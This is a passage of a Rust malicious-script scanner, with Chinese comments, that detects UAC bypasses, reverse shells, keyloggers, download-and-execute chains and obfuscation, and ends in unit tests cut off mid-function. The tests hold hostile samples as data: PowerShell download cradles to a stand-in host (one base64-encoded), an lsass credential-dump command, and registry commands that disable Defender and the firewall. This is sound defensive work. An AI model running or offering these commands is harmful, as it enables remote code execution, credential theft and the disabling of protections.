    let mut hits = Vec::new();
    let low: &str = ctx.compact.as_ref();
    if contains_any(low, &["fodhelper", "computerdefaults", "sdclt", "eventvwr"]) {
        for m in RE_FODHELPER.find_iter(low) {
            let window = window_around(low, m.start(), m.end(), 500, 500);
            if RE_UAC_REG.is_match(window) && RE_UAC_TARGET.is_match(window) {
                hits.push(hit("uac_bypass_fodhelper"));
                break;
            }
        }
    }
    if installutil_uac_bypass(low) {
        hits.push(hit("uac_bypass_installutil"));
    }
    if contains_any(low, &["vmware", "virtualbox", "qemu", "hyper-v", "vbox"])
        && RE_VM_QUERY.is_match(low)
    {
        hits.push(hit("vm_detect"));
    }
    if (low.contains("debugger") || low.contains("isdebuggerpresent"))
        && RE_ANTI_DEBUG.is_match(low)
    {
        hits.push(hit("anti_debug"));
    }
    if low.contains("runas")
        && RE_RUNAS.is_match(low)
        && RE_RUNAS_TARGET.is_match(low)
    {
        hits.push(hit("elevation_request"));
    }
    hits
}

fn vbs_assignment_rhs(low: &str, line_start: usize, var: &str) -> Option<String> {
    // 只解析 .Run/.Exec 前最近的简单变量赋值；RHS 再由强载荷正则复核，
    // 避免把 adplus 的 "cmd /c tlist.exe ..." / cdb 调试命令误判。
    let prefix_start = floor_boundary(low, line_start.saturating_sub(1600));
    let prefix = &low[prefix_start..line_start];
    for raw_line in prefix.lines().rev() {
        let mut line = raw_line.trim();
        if line.is_empty() || line.starts_with('\'') || line.starts_with("//") {
            continue;
        }
        for kw in ["set ", "var ", "let ", "const "] {
            if let Some(rest) = line.strip_prefix(kw) {
                line = rest.trim_start();
                break;
            }
        }
        if let Some(eq) = line.find('=') {
            if eq > 0 && line[..eq].trim() == var {
                return Some(line[eq + 1..].trim().to_string());
            }
        }
    }
    None
}

fn collect_vbs(ctx: &Ctx<'_>) -> Vec<Hit> {
    let mut hits = Vec::new();
    if !matches!(ctx.kind, "vbs" | "js" | "wsf" | "hta") {
        return hits;
    }
    let low: &str = ctx.compact.as_ref();
    let shell = RE_VBS_SHELL.is_match(low);
    if shell {
        // 方法名与点之间不能有空白，且只在该调用所在逻辑行内出现可疑
        // 载荷时计入；避免注释里的 ". Run the /dstatus" 或正常
        // WshShell.Exec("slui.exe ...") 误报。
        for m in RE_VBS_RUN.find_iter(low) {
            let line_start = low[..m.start()].rfind('\n').map(|i| i + 1).unwrap_or(0);
            let line_end = low[m.end()..]
                .find('\n')
                .map(|i| m.end() + i)
                .unwrap_or(low.len());
            let line = &low[line_start..line_end];
            let rel = m.start() - line_start;
            let slice_start = floor_boundary(line, rel.saturating_sub(120));
            let slice_end = ceil_boundary(line, (rel + 420).min(line.len()));
            if RE_VBS_SHELL_PAYLOAD.is_match(&line[slice_start..slice_end]) {
                hits.push(hit("vbs_shell_run"));
                break;
            }
            let tail = window_after(line, rel, 240);
            if let Some(caps) = RE_VBS_RUN_ARG.captures(tail) {
                if let Some(var) = caps.get(1) {
                    if let Some(rhs) = vbs_assignment_rhs(low, line_start, var.as_str()) {
                        if RE_VBS_RUN_STRONG.is_match(&rhs) {
                            hits.push(hit("vbs_shell_run"));
                            break;
                        }
                    }
                }
            }
        }
    }
    if low.contains("internetexplorer.application") {
        if RE_VBS_IE_DOC_ACTION.is_match(low) {
            hits.push(hit("vbs_ie_auto"));
        } else {
            for m in RE_VBS_NAVIGATE.find_iter(low) {
                let window = window_around(low, m.start(), m.end(), 120, 260);
                if RE_VBS_IE_SUSPICIOUS.is_match(window) {
                    hits.push(hit("vbs_ie_auto"));
                    break;
                }
            }
        }
    } else if low.contains("shell.application") && RE_VBS_SHELL_EXECUTE.is_match(low) {
        // Shell.Application.ShellExecute 常见于标准 UAC 自提权（runas 启动自身），
        // 仅当目标为远程地址、脚本宿主、编码载荷或临时目录可执行/脚本时告警。
        for m in RE_VBS_SHELL_EXECUTE.find_iter(low) {
            let tail: String = low[m.start()..].chars().take(320).collect();
            let cut = tail
                .find(|c| c == '\n' || c == '>')
                .unwrap_or(tail.len());
            if RE_VBS_SHELL_PAYLOAD.is_match(&tail[..cut]) {
                hits.push(hit("vbs_ie_auto"));
                break;
            }
        }
    }
    hits
}

fn collect_shell(ctx: &Ctx<'_>) -> Vec<Hit> {
    let mut hits = Vec::new();
    let low: &str = ctx.compact.as_ref();
    if !(low.trim_start().starts_with("#!")
        || low.contains("wget ")
        || low.contains("curl "))
    {
        return hits;
    }
    if RE_SHELL_DOWNLOAD_TOOL.is_match(low)
        && RE_URL.is_match(low)
        && RE_SHELL_REMOTE_EXEC.is_match(low)
    {
        hits.push(hit("shell_remote_pipe"));
    }
    if low.contains("masscan")
        && RE_MASSCAN_CMD.is_match(low)
        && RE_MASSCAN_BRUTE.is_match(low)
        && RE_MASSCAN_PROTO.is_match(low)
    {
        hits.push(hit("shell_masscan_bruteforce"));
    }
    hits
}

fn collect_obfuscation(ctx: &mut Ctx<'_>) -> Vec<Hit> {
    let mut hits = Vec::new();
    let blobs = ctx.b64_blobs.clone();
    if !blobs.is_empty() {
        let total: usize = blobs.iter().map(String::len).sum();
        let longest = blobs.iter().map(String::len).max().unwrap_or(0);
        if longest >= 1500 || (blobs.len() >= 2 && total >= 2000) {
            hits.push(hit_detail(
                "obf_base64_long",
                format!("{} 块 / 共 {} 字符", blobs.len(), total),
            ));
        }
        let mut decoded_pe = false;
        let mut decoded_script = false;
        for blob in blobs.iter().take(8) {
            let raw = decode_base64(blob);
            if raw.is_empty() {
                continue;
            }
            if raw.len() >= 2 && raw[0] == b'M' && raw[1] == b'Z' {
                decoded_pe = true;
                break;
            }
            let payload = payload_text(blob);
            if !payload.is_empty()
                && payload.as_str() != ctx.text.as_ref()
                && has_script_payload_tokens(&payload)
            {
                decoded_script = true;
                queue_decoded(&mut ctx.decoded_texts, payload);
            }
        }
        if decoded_pe {
            hits.push(hit_detail("obf_base64_pe", "解码后以 MZ 开头"));
        }
        if decoded_script {
            hits.push(hit("obf_base64_script"));
        }
    }

    let mut chr_count = 0usize;
    if ctx.rule.contains("chr") || ctx.rule.contains("char") {
        chr_count = nontrivial_chr_count(&ctx.rule);
    }
    if chr_count >= 20 {
        hits.push(hit_detail(
            "obf_chr_build",
            format!("{chr_count} 次非常规字符码拼接"),
        ));
    }

    if ctx.low.len() >= 2000 && (ctx.low.contains('=') || ctx.low.contains("dim ")) {
        let stats = line_stats(&ctx.text);
        if stats.lines >= 150
            && stats.assign >= 0.55
            && stats.assigned >= 80
            && !hits.iter().any(|item| item.id == "obf_assignment_swarm")
        {
            hits.push(hit_detail(
                "obf_assignment_swarm",
                format!(
                    "{} 行中 {:.0}% 为赋值行、{} 个变量",
                    stats.lines,
                    stats.assign * 100.0,
                    stats.assigned
                ),
            ));
        }
        if stats.lines >= 150 && stats.concat >= 0.22 {
            hits.push(hit_detail(
                "obf_string_concat",
                format!("{:.0}% 的行含字符串拼接", stats.concat * 100.0),
            ));
        }
        if stats.lines >= 150
            && stats.assign >= 0.70
            && stats.assigned >= 80
            && stats.random_assigned as f64 / stats.assigned.max(1) as f64 >= 0.60
        {
            hits.push(hit_detail(
                "obf_var_random",
                format!(
                    "{}/{} 个赋值变量名呈随机特征",
                    stats.random_assigned, stats.assigned
                ),
            ));
        }
    }
    if !hits.iter().any(|item| item.id == "obf_string_concat")
        && (ctx.rule.contains('"') || ctx.rule.contains('\''))
    {
        let concat_count = RE_CONCAT_QUOTE.find_iter(&ctx.rule).count();
        let dense_concat = concat_count >= 20 && concat_count * 4000 >= ctx.rule.len();
        let small_concat = concat_count >= 8
            && (ctx.kind == "vbs" || ctx.kind == "js")
            && ctx.rule.len() <= 8000;
        if dense_concat || small_concat {
            hits.push(hit_detail(
                "obf_string_concat",
                format!("{concat_count} 处字符串拼接"),
            ));
        }
    }

    let dynamic_exec = if contains_any(
        &ctx.rule,
        &["eval", "execute", "executeglobal", "iex", "invoke-expression", "scriptblock"],
    ) {
        RE_DYNAMIC_EXEC.is_match(&ctx.rule)
    } else {
        false
    };
    let constructed = !blobs.is_empty()
        || chr_count >= 8
        || hits.iter().any(|item| {
            matches!(
                item.id,
                "obf_assignment_swarm"
                    | "obf_string_concat"
                    | "obf_var_random"
                    | "obf_noise_padding"
            )
        });
    if dynamic_exec && constructed {
        hits.push(hit("obf_dynamic_exec"));
    }
    if RE_EVAL_DECODE.is_match(&ctx.rule) {
        hits.push(hit("obf_eval_decode"));
    }
    let total_blob_len: usize = blobs.iter().map(String::len).sum();
    if dynamic_exec && !blobs.is_empty() && total_blob_len >= 10000 {
        hits.push(hit_detail(
            "obf_nested_b64_eval",
            format!("共 {total_blob_len} 字符 Base64"),
        ));
    }
    if RE_JS_0X.find_iter(&ctx.text).count() >= 20
        && (ctx.rule.contains("while(!![])")
            || ctx.rule.contains("while (!![])")
            || ctx.rule.contains("parseint("))
    {
        hits.push(hit("js_obfuscator_io"));
    }
    let noise_markers = ["!@@@@!", "____|$|____", "~#*@*#~"];
    if noise_markers
        .iter()
        .any(|marker| ctx.text.matches(marker).count() >= 20)
    {
        hits.push(hit("obf_noise_padding"));
        if ctx.low.contains("eval(") && !hits.iter().any(|item| item.id == "obf_dynamic_exec") {
            hits.push(hit("obf_dynamic_exec"));
        }
    }
    if RE_CREATEOBJECT_REPLACE.is_match(&ctx.rule) && ctx.rule.contains(".run") {
        hits.push(hit("vbs_obf_createobject"));
    }
    if RE_HEX_BLOB.find_iter(&ctx.text).count() >= 1 {
        hits.push(hit("obf_hex_blob"));
    }
    if ctx.kind == "bat" && ctx.low.contains('^') {
        let caret = RE_CARET_ESCAPE.find_iter(&ctx.low).count();
        if caret >= 8 {
            hits.push(hit_detail("obf_caret_escape", format!("{caret} 处 ^ 转义")));
        }
    }
    if ctx.low.contains("\\x") {
        let hex_count = RE_HEX_ESCAPE.find_iter(&ctx.low).count();
        if hex_count >= 16 {
            hits.push(hit_detail("obf_hex_escapes", format!("{hex_count} 处 \\x 转义")));
        }
    }
    hits
}

// ---------------------------------------------------------------------------
// 调度与第二层解码载荷
// ---------------------------------------------------------------------------

fn merge_dedupe(cols: Vec<Vec<Hit>>) -> Vec<Hit> {
    let mut merged: Vec<Hit> = Vec::new();
    for group in cols {
        for item in group {
            if !merged.iter().any(|existing| existing.id == item.id) {
                merged.push(item);
            }
        }
    }
    merged
}

fn reverse_shell_activity(low: &str) -> bool {
    if low.contains("tcpclient")
        && RE_TCP_STREAM.is_match(low)
        && (RE_TCP_EXEC.is_match(low)
            || (RE_TCP_IO.is_match(low)
                && contains_any(low, &["while", "$true", "for (", "for("])))
    {
        return true;
    }
    if (low.contains("system.net.sockets.socket") || low.contains("net.sockets.socket"))
        && RE_SOCKET_CONNECT.is_match(low)
        && RE_SOCKET_SEND.is_match(low)
    {
        return true;
    }
    if (low.contains("/dev/tcp/") || low.contains("/dev/udp/")) && RE_DEV_TCP_EXEC.is_match(low) {
        return true;
    }
    if RE_NETCAT_EXEC.is_match(low) || RE_SOCAT_EXEC.is_match(low) {
        return true;
    }
    if low.contains("socket.socket(")
        && RE_PY_SOCKET_CONNECT.is_match(low)
        && RE_SHELL_EXEC_MARKERS.is_match(low)
    {
        return true;
    }
    false
}

fn spyware_keylogger(low: &str) -> bool {
    if low.contains("getasynckeystate") && RE_KEYLOOP.is_match(low) {
        return true;
    }
    if low.contains("setwindowshookex")
        && RE_KEYBOARD_HOOK.is_match(low)
        && RE_HOOK_LOOP.is_match(low)
    {
        return true;
    }
    false
}

fn spyware_screen_capture(low: &str) -> bool {
    if low.contains("copyfromscreen") && RE_BITMAP.is_match(low) && RE_SCREEN_SAVE.is_match(low) {
        return true;
    }
    if RE_BITBLT.is_match(low)
        && low.contains("createcompatiblebitmap")
        && RE_BITMAP_SAVE.is_match(low)
    {
        return true;
    }
    false
}

fn collect_remote_spyware(ctx: &Ctx<'_>) -> Vec<Hit> {
    let mut hits = Vec::new();
    let low: &str = ctx.compact.as_ref();
    if reverse_shell_activity(low) {
        hits.push(hit("reverse_shell"));
    }
    if spyware_keylogger(low) {
        hits.push(hit("spyware_keylogger"));
    }
    if spyware_screen_capture(low) {
        hits.push(hit("spyware_screen_capture"));
    }
    hits
}

fn collect_signals(ctx: &mut Ctx<'_>) -> Vec<Hit> {
    let browser_only = ctx.kind == "js" && !has_wsh_markers(&ctx.low);
    let mut cols: Vec<Vec<Hit>> = Vec::new();
    if browser_only {
        cols.push(collect_browser(ctx));
    } else {
        cols.push(collect_watchdog(ctx));
        cols.push(collect_scheduled_tasks(ctx));
        cols.push(collect_powershell(ctx));
        cols.push(collect_downloaders(ctx));
        cols.push(collect_persistence(ctx));
        cols.push(collect_destructive(ctx));
        cols.push(collect_credentials(ctx));
        cols.push(collect_defense_evasion(ctx));
        cols.push(collect_worm(ctx));
        cols.push(collect_vbs(ctx));
        cols.push(collect_shell(ctx));
        cols.push(collect_remote_spyware(ctx));
        cols.push(collect_obfuscation(ctx));
        cols.push(collect_misc(ctx));
        cols.push(collect_browser(ctx));
    }
    merge_dedupe(cols)
}

fn guess_kind_no_suffix(text: &str) -> &'static str {
    let head: String = text.chars().take(4096).collect::<String>().to_lowercase();
    if head.contains("<html") || head.contains("<script") {
        return "hta";
    }
    if head.contains("@echo off") || head.contains("goto ") || head.contains("tasklist") {
        return "bat";
    }
    if head.contains("param(") || (head.contains('$') && head.contains("get-")) {
        return "ps1";
    }
    if head.contains("createobject(") || head.contains("wscript.") || head.contains("dim ") {
        return "vbs";
    }
    "script"
}

/// 扫描已解码的脚本文本，返回 `signals: [{id, detail?, decoded?}]`。
pub fn scan_text<'a>(text: &'a str, kind: &'a str) -> Result<Value, String> {
    if text.len() > 8 * 1024 * 1024 {
        return Err("脚本超过 8MB 文本上限".to_string());
    }
    let low: SharedStr<'a> = lowercase_shared(text);
    let browser_only = kind == "js" && !has_wsh_markers(&low);
    let b64_blobs = if browser_only { Vec::new() } else { find_base64_blobs(text) };
    // 无需遮蔽 Base64 时复用 low（已是小写时直接借用原文，零整段副本）。
    let rule: SharedStr<'a> = if browser_only || b64_blobs.is_empty() {
        low.clone()
    } else {
        SharedStr::from_arc(lowercase_owned_arc(mask_long_base64(text)))
    };
    // 归一化无改动时 compact 也复用 rule，省去整段文本副本。
    let compact: SharedStr<'a> = match normalize(&rule, kind, !browser_only) {
        Cow::Borrowed(_) => rule.clone(),
        Cow::Owned(text) => SharedStr::from_owned(text),
    };
    let mut ctx = Ctx {
        text: Cow::Borrowed(text),
        low,
        rule,
        compact,
        kind,
        b64_blobs,
        decoded_texts: Vec::new(),
    };
    let mut evidence = collect_signals(&mut ctx);

    // 直接取走已排队的解码载荷（最多 2 段），不再 clone 整段载荷文本。
    let decoded: Vec<String> = ctx.decoded_texts.drain(..).take(2).collect();
    for payload in decoded {
        let mut sub_kind = guess_kind_no_suffix(&payload);
        if sub_kind == "script" {
            sub_kind = "ps1";
        }
        let sub_low: Arc<str> = lowercase_arc(&payload);
        let sub_blobs = find_base64_blobs(&payload);
        let sub_rule: SharedStr<'_> = if sub_blobs.is_empty() {
            SharedStr::from_arc(Arc::clone(&sub_low))
        } else {
            SharedStr::from_arc(lowercase_owned_arc(mask_long_base64(&payload)))
        };
        let sub_compact: SharedStr<'_> = match normalize(&sub_rule, sub_kind, true) {
            Cow::Borrowed(_) => sub_rule.clone(),
            Cow::Owned(text) => SharedStr::from_owned(text),
        };
        let mut sub = Ctx {
            text: Cow::Owned(payload),
            low: SharedStr::from_arc(sub_low),
            rule: sub_rule,
            compact: sub_compact,
            kind: sub_kind,
            b64_blobs: sub_blobs,
            decoded_texts: Vec::new(),
        };
        for mut item in collect_signals(&mut sub) {
            item.decoded = true;
            evidence.push(item);
        }
    }

    let mut deduped: Vec<Hit> = Vec::new();
    for item in evidence {
        if !deduped.iter().any(|existing| existing.id == item.id) {
            deduped.push(item);
        }
    }
    let signals: Vec<Value> = deduped
        .into_iter()
        .map(|item| {
            let mut obj = serde_json::Map::new();
            obj.insert("id".to_string(), json!(item.id));
            if !item.detail.is_empty() {
                obj.insert("detail".to_string(), json!(item.detail));
            }
            if item.decoded {
                obj.insert("decoded".to_string(), json!(true));
            }
            Value::Object(obj)
        })
        .collect();
    Ok(json!({"signals": signals}))
}

// ---------------------------------------------------------------------------
// 字节入口：二进制/编码识别 + 截断 + 规则扫描（Rust 化 analyze 热路径）
// ---------------------------------------------------------------------------

const MAX_TEXT_CHARS: usize = 4 * 1024 * 1024;

fn looks_like_pe(data: &[u8]) -> bool {
    if data.len() < 0x40 || &data[..2] != b"MZ" {
        return false;
    }
    let offset = u32::from_le_bytes([data[0x3C], data[0x3D], data[0x3E], data[0x3F]]) as usize;
    offset > 0 && offset.saturating_add(4) <= data.len() && &data[offset..offset + 4] == b"PE\0\0"
}

fn binary_magic(data: &[u8]) -> &'static str {
    let head = &data[..data.len().min(16)];
    if looks_like_pe(data) {
        "pe"
    } else if head.starts_with(b"\x7fELF") {
        "elf"
    } else if head.starts_with(b"PK\x03\x04") {
        "zip"
    } else if head.starts_with(b"\x1f\x8b") {
        "gzip"
    } else if head.starts_with(b"Rar!") {
        "rar"
    } else if head.starts_with(b"7z\xbc\xaf\x27\x1c") {
        "7z"
    } else if head.starts_with(b"\xd0\xcf\x11\xe0") {
        "ole"
    } else {
        ""
    }
}

fn printable_ratio(text: &str) -> f64 {
    let mut total = 0usize;
    let mut bad = 0usize;
    for c in text.chars().take(65536) {
        total += 1;
        if is_nonprintable_char(c) {
            bad += 1;
        }
    }
    if total == 0 {
        0.0
    } else {
        1.0 - bad as f64 / total as f64
    }
}

fn take_chars_bounded(text: &str) -> (Cow<'_, str>, bool) {
    // 常见情况：UTF-8 字节数已不超过 4M，字符数必然也不超限，零拷贝借用。
    if text.len() <= MAX_TEXT_CHARS {
        return (Cow::Borrowed(text), false);
    }
    // 纯 ASCII 一字节一字符：直接按字节切片，避免 4M 次逐字符循环与整段复制。
    if text.is_ascii() {
        return (Cow::Borrowed(&text[..MAX_TEXT_CHARS]), true);
    }
    let mut out = String::with_capacity(text.len().min(MAX_TEXT_CHARS));
    let mut count = 0usize;
    for c in text.chars() {
        if count >= MAX_TEXT_CHARS {
            return (Cow::Owned(out), true);
        }
        out.push(c);
        count += 1;
    }
    (Cow::Owned(out), false)
}

fn decode_utf16_prefix(data: &[u8], le: bool) -> (String, bool) {
    let usable = data.len() & !1;
    let units = data[..usable].chunks_exact(2).map(|pair| {
        if le {
            u16::from_le_bytes([pair[0], pair[1]])
        } else {
            u16::from_be_bytes([pair[0], pair[1]])
        }
    });
    let mut out = String::new();
    let mut count = 0usize;
    for decoded in char::decode_utf16(units) {
        if count >= MAX_TEXT_CHARS {
            return (out, true);
        }
        out.push(decoded.unwrap_or('\u{FFFD}'));
        count += 1;
    }
    if data.len() % 2 == 1 {
        if count >= MAX_TEXT_CHARS {
            return (out, true);
        }
        out.push('\u{FFFD}');
    }
    (out, false)
}

fn decode_utf16_candidates(data: &[u8]) -> Option<(String, &'static str, bool)> {
    let head = &data[..data.len().min(8192)];
    let even_nul = head.iter().step_by(2).filter(|&&b| b == 0).count();
    let odd_nul = head.iter().skip(1).step_by(2).filter(|&&b| b == 0).count();
    let pair = (head.len() / 2).max(1);
    let ratio = |n: usize| n as f64 / pair as f64;
    if ratio(odd_nul) >= 0.20 && odd_nul >= even_nul * 3 {
        let (text, truncated) = decode_utf16_prefix(data, true);
        return Some((text, "utf-16-le", truncated));
    }
    if ratio(even_nul) >= 0.20 && even_nul >= odd_nul * 3 {
        let (text, truncated) = decode_utf16_prefix(data, false);
        return Some((text, "utf-16-be", truncated));
    }
    let mut best: Option<(String, &'static str, bool, f64)> = None;
    for (le, label) in [(true, "utf-16-le"), (false, "utf-16-be")] {
        let (text, truncated) = decode_utf16_prefix(data, le);
        if !text_likeness(&text) {
            continue;
        }
        let score = printable_ratio(&text);
        if best.as_ref().map(|item| score > item.3).unwrap_or(true) {
            best = Some((text, label, truncated, score));
        }
    }
    best.map(|(text, label, truncated, _)| (text, label, truncated))
}

enum DecodedScript<'a> {
    Text(Cow<'a, str>, &'static str, bool),
    NotText,
    /// 非 UTF-8/UTF-16 编码（cp936/latin-1 等）交回 Python 回退路径，保持语义一致。
    Fallback,
}

fn decode_script_bytes_prefix<'a>(data: &'a [u8]) -> DecodedScript<'a> {
    if data.is_empty() {
        return DecodedScript::NotText;
    }
    if data.starts_with(b"\xef\xbb\xbf") {
        return match std::str::from_utf8(&data[3..]) {
            Ok(text) if text_likeness(text) => {
                let (text, truncated) = take_chars_bounded(text);
                DecodedScript::Text(text, "utf-8-sig", truncated)
            }
            Ok(_) => DecodedScript::NotText,
            Err(_) => DecodedScript::Fallback,
        };
    }
    if data.starts_with(b"\xff\xfe") {
        let (text, truncated) = decode_utf16_prefix(&data[2..], true);
        return if text_likeness(&text) {
            DecodedScript::Text(Cow::Owned(text), "utf-16-le", truncated)
        } else {
            DecodedScript::NotText
        };
    }
    if data.starts_with(b"\xfe\xff") {
        let (text, truncated) = decode_utf16_prefix(&data[2..], false);
        return if text_likeness(&text) {
            DecodedScript::Text(Cow::Owned(text), "utf-16-be", truncated)
        } else {
            DecodedScript::NotText
        };
    }
    let sample = &data[..data.len().min(8192)];
    let nul = sample.iter().filter(|&&b| b == 0).count();
    if nul >= 4.max(sample.len() / 8) {
        return match decode_utf16_candidates(data) {
            Some((text, label, truncated)) if text_likeness(&text) => {
                DecodedScript::Text(Cow::Owned(text), label, truncated)
            }
            _ => DecodedScript::NotText,
        };
    }
    match std::str::from_utf8(data) {
        Ok(text) if text_likeness(text) => {
            let (text, truncated) = take_chars_bounded(text);
            DecodedScript::Text(text, "utf-8", truncated)
        }
        _ => DecodedScript::Fallback,
    }
}

fn looks_like_markup(text: &str) -> bool {
    let head: String = text.chars().take(4096).collect::<String>().trim_start().to_lowercase();
    if ["<!doctype", "<html", "<svg", "<?xml", "<style"]
        .iter()
        .any(|prefix| head.starts_with(prefix))
    {
        return true;
    }
    let sample: String = text.chars().take(200000).collect::<String>().to_lowercase();
    let css = ["@media", "font-family:", "border-radius:", "background-color:"]
        .iter()
        .map(|item| sample.matches(item).count())
        .sum::<usize>();
    let js = ["function", "=>", "module.exports", "require(", "import ", "export "]
        .iter()
        .map(|item| sample.matches(item).count())
        .sum::<usize>();
    css >= 8 && css >= js * 2
}

fn looks_like_script_text(text: &str) -> bool {
    let stripped = text.trim_start_matches(|c| matches!(c, '\u{feff}' | ' ' | '\t' | '\r' | '\n'));
    let head: String = stripped.chars().take(4096).collect::<String>().to_lowercase();
    if head.is_empty() {
        return false;
    }
    const MARKERS: &[&str] = &[
        "#!", "@echo", "rem ", "setlocal", "goto ", "call ", ":loop",
        "powershell", "pwsh", "cmd /", "cscript", "wscript", "mshta",
        "createobject", "getobject", "activexobject", "shell.application",
        "document.write", "unescape(", "<script", "on error resume next",
        "add-type", "runtime.interopservices", "frombase64string", "downloadstring",
        "eval(", "wget ", "curl ", "chmod ", "cd /tmp", "var ",
        "!@@@@!", "____|$|____", "reg add", "reg delete",
    ];
    MARKERS.iter().any(|marker| head.contains(marker))
}

fn kind_for_suffix(suffix: &str) -> Option<&'static str> {
    match suffix {
        ".bat" | ".cmd" => Some("bat"),
        ".ps1" => Some("ps1"),
        ".vbs" | ".vbe" => Some("vbs"),
        ".js" | ".jse" => Some("js"),
        ".wsf" => Some("wsf"),
        ".hta" => Some("hta"),
        _ => None,
    }
}

fn not_applicable_json(reason: impl Into<String>, kind: &str) -> Value {
    json!({
        "handled": true,
        "applicable": false,
        "kind": kind,
        "reason": reason.into(),
    })
}

/// 字节级脚本分析入口：二进制识别、编码探测、4M 字符截断、格式闸门、
/// 类型推断和规则扫描都在 Rust 内完成；只有依赖 cp936/latin-1 解码的
/// 极少数输入返回 `handled=false`，由 Python 回退链保持原语义。
pub fn analyze_bytes(data: &[u8], suffix: &str) -> Result<Value, String> {
    if data.is_empty() {
        return Ok(not_applicable_json("空文件，脚本链不适用", "other"));
    }
    let magic = binary_magic(data);
    if !magic.is_empty() {
        return Ok(not_applicable_json(
            format!("内容是 {} 二进制（不是脚本文本），脚本链不适用", magic.to_uppercase()),
            magic,
        ));
    }
    let (text, encoding, truncated) = match decode_script_bytes_prefix(data) {
        DecodedScript::Text(text, encoding, truncated) => (text, encoding, truncated),
        DecodedScript::NotText => {
            return Ok(not_applicable_json(
                "内容无法解码为文本（二进制/损坏），脚本链不适用",
                "binary",
            ));
        }
        DecodedScript::Fallback => return Ok(json!({"handled": false})),
    };
    if kind_for_suffix(suffix).is_none() && !looks_like_script_text(&text) {
        return Ok(not_applicable_json(
            "无脚本扩展名且内容不像脚本（无 shebang/BAT/WSH/HTML 标记），脚本链不适用",
            "other",
        ));
    }
    if suffix == ".js" && looks_like_markup(&text) {
        return Ok(not_applicable_json(
            "内容为 CSS/HTML/SVG 标记（扩展名是 .js），脚本链不适用",
            "markup",
        ));
    }
    let kind = kind_for_suffix(suffix).unwrap_or_else(|| guess_kind_no_suffix(&text));
    if text.len() > 8 * 1024 * 1024 {
        return Ok(json!({"handled": false}));
    }
    let scan = match scan_text(&text, kind) {
        Ok(value) => value,
        Err(_) => return Ok(json!({"handled": false})),
    };
    Ok(json!({
        "handled": true,
        "applicable": true,
        "kind": kind,
        "encoding": encoding,
        "truncated": truncated,
        "signals": scan.get("signals").cloned().unwrap_or_else(|| json!([])),
    }))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ids(text: &str, kind: &str) -> Vec<String> {
        let result = scan_text(text, kind).expect("scan");
        result["signals"]
            .as_array()
            .unwrap()
            .iter()
            .map(|item| item["id"].as_str().unwrap().to_string())
            .collect()
    }

    #[test]
    fn detects_concatenated_powershell_cradle() {
        let found = ids(
            "IEX ([Text.Encoding]::UTF8.GetString((New-Object Net.WebClient).\"Dow\" + \"nloadData\"(\"http://x.invalid/a\")))",
            "ps1",
        );
        assert!(found.contains(&"ps_iex".to_string()));
        assert!(found.contains(&"ps_download".to_string()));
    }

    #[test]
    fn avoids_benign_marshal_and_mp_false_positive() {
        let marshal = "$b = [Runtime.InteropServices.Marshal]::SecureStringToBSTR($s)\n[Runtime.InteropServices.Marshal]::PtrToStringBSTR($b)\n";
        assert!(!ids(marshal, "ps1").contains(&"ps_marshal_shellcode".to_string()));
        let mp = "Set-MpPreference -DisableRealtimeMonitoring $false\n";
        assert!(!ids(mp, "ps1").contains(&"ps_defender_exclusion".to_string()));
        let mp_true = "Set-MpPreference -DisableRealtimeMonitoring $true\n";
        assert!(ids(mp_true, "ps1").contains(&"ps_defender_exclusion".to_string()));
    }

    #[test]
    fn decodes_split_base64_argument() {
        let payload = "IEX (New-Object Net.WebClient).DownloadString('http://x.invalid/a')";
        let b64 = B64.encode(payload.as_bytes());
        let (a, b) = b64.split_at(40);
        let script = format!("[Convert]::FromBase64String(\"{a}\" + \"{b}\")\n");
        let found = ids(&script, "ps1");
        assert!(found.contains(&"ps_frombase64".to_string()));
        assert!(found.contains(&"ps_iex".to_string()));
    }

    #[test]
    fn benign_vbs_log_writer_is_not_worm_infection() {
        let script = "Set fso = CreateObject(\"Scripting.FileSystemObject\")\r\nSet f = fso.OpenTextFile(\"C:\\logs\\app.log\", 2, True)\r\nf.WriteLine \"start\"\r\n";
        assert!(!ids(script, "vbs").contains(&"worm_file_infection".to_string()));
    }

    #[test]
    fn decodes_utf16be_base64_payload() {
        let payload = "IEX (New-Object Net.WebClient).DownloadString('http://x.invalid/a')";
        let mut bytes = Vec::new();
        for unit in payload.encode_utf16() {
            bytes.extend_from_slice(&unit.to_be_bytes());
        }
        let b64 = B64.encode(bytes);
        let script = format!("[Convert]::FromBase64String('{b64}')\n");
        let found = ids(&script, "ps1");
        assert!(found.contains(&"ps_frombase64".to_string()));
        assert!(found.contains(&"ps_iex".to_string()));
        assert!(found.contains(&"ps_download".to_string()));
    }

    #[test]
    fn defender_registry_is_line_scoped_and_joins_ps_continuation() {
        let cross = "@echo off\r\nreg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\" /v DisableAntiSpyware /t REG_DWORD /d 0 /f\r\nreg add \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\" /v Upd /t REG_DWORD /d 1 /f\r\n";
        assert!(!ids(cross, "bat").contains(&"defense_defender_registry".to_string()));
        let continuation = "Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' `\n  -Name DisableAntiSpyware `\n  -Value $true\n";
        assert!(ids(continuation, "ps1").contains(&"defense_defender_registry".to_string()));
        let zero = "Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' -Name DisableAntiSpyware -Value $false\n";
        assert!(!ids(zero, "ps1").contains(&"defense_defender_registry".to_string()));
    }

    #[test]
    fn credential_and_firewall_registry_rules_with_benign_negatives() {
        assert!(ids("rundll32 comsvcs.dll, MiniDump 123 lsass.dmp full", "bat")
            .contains(&"credential_dump".to_string()));
        assert!(!ids("procdump.exe -ma notepad.exe notepad.dmp", "bat")
            .contains(&"credential_dump".to_string()));
        assert!(!ids("reg save HKLM\\Software C:\\sw.hiv", "bat")
            .contains(&"credential_dump".to_string()));
        let fw_off = "reg add \"HKLM\\SYSTEM\\CurrentControlSet\\Services\\SharedAccess\\Parameters\\FirewallPolicy\\StandardProfile\" /v EnableFirewall /t REG_DWORD /d 0 /f\r\n";
        let fw_on = "reg add \"HKLM\\SYSTEM\\CurrentControlSet\\Services\\SharedAccess\\Parameters\\FirewallPolicy\\StandardProfile\" /v EnableFirewall /t REG_DWORD /d 1 /f\r\n";
        assert!(ids(fw_off, "bat").contains(&"defense_firewall_disable".to_string()));
        assert!(!ids(fw_on, "bat").contains(&"defense_firewall_disable".to_string()));
    }

    #[test]
    fn eval_decode_requires_execution_context() {
